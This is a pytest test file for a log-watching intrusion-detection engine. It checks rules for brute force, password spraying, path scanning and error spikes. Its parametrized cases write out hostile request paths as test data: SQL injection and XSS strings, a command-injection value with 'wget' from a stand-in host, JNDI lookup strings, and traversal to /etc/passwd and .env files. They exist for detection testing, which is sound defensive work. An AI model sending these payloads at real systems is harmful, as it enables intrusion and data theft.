from __future__ import annotations

import time
from collections.abc import Callable

import pytest

from log_watch.engine import Alert, Engine, decode
from log_watch.events import Event
from log_watch.rules import load_rules
from tests.conftest import T0, failed, ok, web

Run = Callable[..., list[Alert]]


def names(alerts: list[Alert]) -> list[str]:
    return [alert.finding.rule for alert in alerts if alert.is_new]


def test_brute_force_limit_is_exact(run: Run) -> None:
    assert names(run(failed(i) for i in range(9))) == []
    assert names(run(failed(i) for i in range(10))) == ["brute-force"]


def test_brute_force_window_is_exact(run: Run) -> None:
    assert names(run(failed(i * 300 / 9) for i in range(10))) == ["brute-force"]
    assert names(run(failed(i * 34) for i in range(19))) == []


def test_repeated_line_counts_many_times(run: Run) -> None:
    assert names(run([failed(0), failed(1, count=9)])) == ["brute-force"]


def test_one_attack_is_one_finding_with_the_full_count(run: Run) -> None:
    alerts = run(failed(i) for i in range(500))
    assert len(alerts) == 1
    assert alerts[0].finding.seen.count == 500
    assert alerts[0].finding.seen.last_seen == T0 + 499


def test_long_attack_gives_a_reminder_and_a_later_one_is_new(run: Run) -> None:
    alerts = run(failed(i * 10) for i in range(200))  # 33 minutes
    assert [alert.is_new for alert in alerts] == [True, False, False]
    alerts = run([*(failed(i) for i in range(10)), *(failed(5000 + i) for i in range(10))])
    assert names(alerts) == ["brute-force", "brute-force"]


def test_addresses_and_logs_are_counted_apart(run: Run) -> None:
    assert names(run(failed(i, ip=f"203.0.113.{i % 2}") for i in range(18))) == []
    events = [failed(i) for i in range(18)]
    for event in events[::2]:
        event.source = "odoo"
    assert names(run(events)) == []


def test_password_spraying(run: Run) -> None:
    assert names(run(failed(i, user=f"u{i}") for i in range(5))) == []
    assert names(run(failed(i, user=f"u{i}") for i in range(6))) == ["password-spraying"]
    assert "password-spraying" not in names(run(failed(i, user=f"u{i % 5}") for i in range(50)))


def test_account_under_attack(run: Run) -> None:
    alerts = run(failed(i, ip=f"203.0.113.{i}", user="asha") for i in range(6))
    assert names(alerts) == ["account-under-attack"] and alerts[0].finding.key == "asha"


def test_success_after_failures(run: Run) -> None:
    assert names(run([*(failed(i) for i in range(4)), ok(5)])) == []
    alerts = run([*(failed(i) for i in range(5)), ok(6)])
    assert names(alerts) == ["success-after-failures"]
    finding = alerts[0].finding
    assert finding.notes == ["login as 'root' worked after 5 failed logins"]
    assert finding.seen.evidence[-1].text == "ok line"
    assert names(run([*(failed(i) for i in range(5)), ok(1000)])) == []
    assert names(run([*(failed(i) for i in range(5)), ok(6, ip="192.0.2.1")])) == []


def test_path_scanning_counts_pages_not_requests(run: Run) -> None:
    assert names(run(web(i, f"/a?x={i}", 404) for i in range(60))) == []
    assert names(run(web(i, f"/{i}", 200) for i in range(60))) == []
    assert names(run(web(i, f"/{i}", 404) for i in range(20))) == ["path-scanning"]


@pytest.mark.parametrize(
    ("path", "rule"),
    [
        ("/x?id=1%20UNION%20ALL%20SELECT%201", "injection-probe"),
        ("/x?id=1+union+select+1", "injection-probe"),
        ("/x?id=1/**/UNION/**/SELECT/**/1", "injection-probe"),
        ("/x?id=1%2527%2520OR%2520%25271%2527=%25271", "injection-probe"),
        ("/x?id=1\\x22 or \\x221\\x22=\\x221", "injection-probe"),
        ("/x?q=%3Cscript%3Ealert(1)", "injection-probe"),
        ("/x?h=a;wget%20http://example.com/a", "injection-probe"),
        ("/x?h=a|id", "injection-probe"),
        ("/x?u=${jndi:ldap://example.com/a}", "injection-probe"),
        ("/x?f=../../etc/hosts", "path-traversal"),
        ("/%2e%2e/%2e%2e/x", "path-traversal"),
        ("/x?f=%252e%252e%252fx", "path-traversal"),
        ("/x?f=/etc/passwd", "path-traversal"),
        ("/.env", "sensitive-files"),
        ("/app/.env.production", "sensitive-files"),
        ("/.git/config", "sensitive-files"),
        ("/backup.sql", "sensitive-files"),
    ],
)
def test_attack_text(run: Run, path: str, rule: str) -> None:
    assert names(run([web(0, path)])) == [rule]


@pytest.mark.parametrize(
    "path",
    [
        "/", "/search?q=o%27brien", "/search?q=select+a+gift", "/environment", "/a..b/c",
        "/blog/how-to-use-git", "/shop?sort=price&id=4", "/search?q=rock+and+roll+=+fun",
        "/docs/script.html", "/search?q=cat;dog", "/v1..2/notes",
    ],
)  # fmt: skip
def test_normal_requests(run: Run, path: str) -> None:
    assert run([web(0, path)]) == []


def test_browser_names(run: Run) -> None:
    old_phone = "Mozilla/5.0 (Linux; U; Android 4.0; id; Phone) AppleWebKit/534.30"
    assert run([web(0, "/", agent=old_phone)]) == []
    assert names(run([web(0, "/", agent="${jndi:ldap://x}")])) == ["injection-probe"]


def test_error_spike_compares_with_the_hour_before(run: Run) -> None:
    quiet = [web(i * 600, "/", 500) for i in range(6)]
    burst = [web(3600 + i, "/", 502) for i in range(30)]
    alerts = run([*quiet, *burst])
    assert names(alerts) == ["web-error-spike"]
    assert alerts[0].finding.seen.first_seen >= T0 + 3300
    # The same number of errors is not a spike on a server that always has many.
    always = [web(i * 10, "/", 500) for i in range(720)]
    assert len(names(run([*always, *(web(7200 + i, "/", 502) for i in range(30))]))) <= 1
    later = Engine(load_rules())
    for event in always:
        list(later.process(event))
    before = len(later.findings)
    for i in range(30):
        list(later.process(web(7200 + i, "/", 502)))
    assert len(later.findings) == before


def test_allow_lists(run: Run) -> None:
    events = [failed(i) for i in range(20)]
    assert run(events, allow_ips=["203.0.113.0/24"]) == []
    assert run(events, allow_users=["root"]) == []
    assert len(run(events, allow_ips=["192.0.2.0/24"])) == 1


def test_clock_jumping_back_is_not_an_attack(run: Run) -> None:
    assert names(run(failed(-i * 4000) for i in range(30))) == []


def test_memory_is_bounded() -> None:
    engine = Engine(load_rules(), max_keys=100, max_findings=50)
    for number in range(5000):
        ip = f"198.51.{number // 256}.{number % 256}"
        for _ in engine.process(web(number / 100, "/.env", 404, ip=ip)):
            pass
    assert all(len(states) <= 100 for states in engine._states.values())
    assert len(engine.findings) == 50 and engine.not_kept == 4950


@pytest.mark.parametrize(
    "text",
    ["union " * 3000, "union" + " " * 16000, "' " * 8000, ";" * 16000, "${" * 8000, "../" * 5000,
     "/*" * 8000, "%25" * 5000, "<script" * 2000, "$(" * 8000, "\"or" * 5000],
)  # fmt: skip
def test_hostile_text_cannot_slow_the_patterns(run: Run, text: str) -> None:
    start = time.perf_counter()
    run([Event(T0, "web_request", "web", "203.0.113.5", path=text, agent=text, referer=text)])
    assert time.perf_counter() - start < 0.5


def test_decode() -> None:
    assert decode("a%252Fb") == "a/b"
    assert decode("\\x41") == "A"
    assert decode("%zz%") == "%zz%"
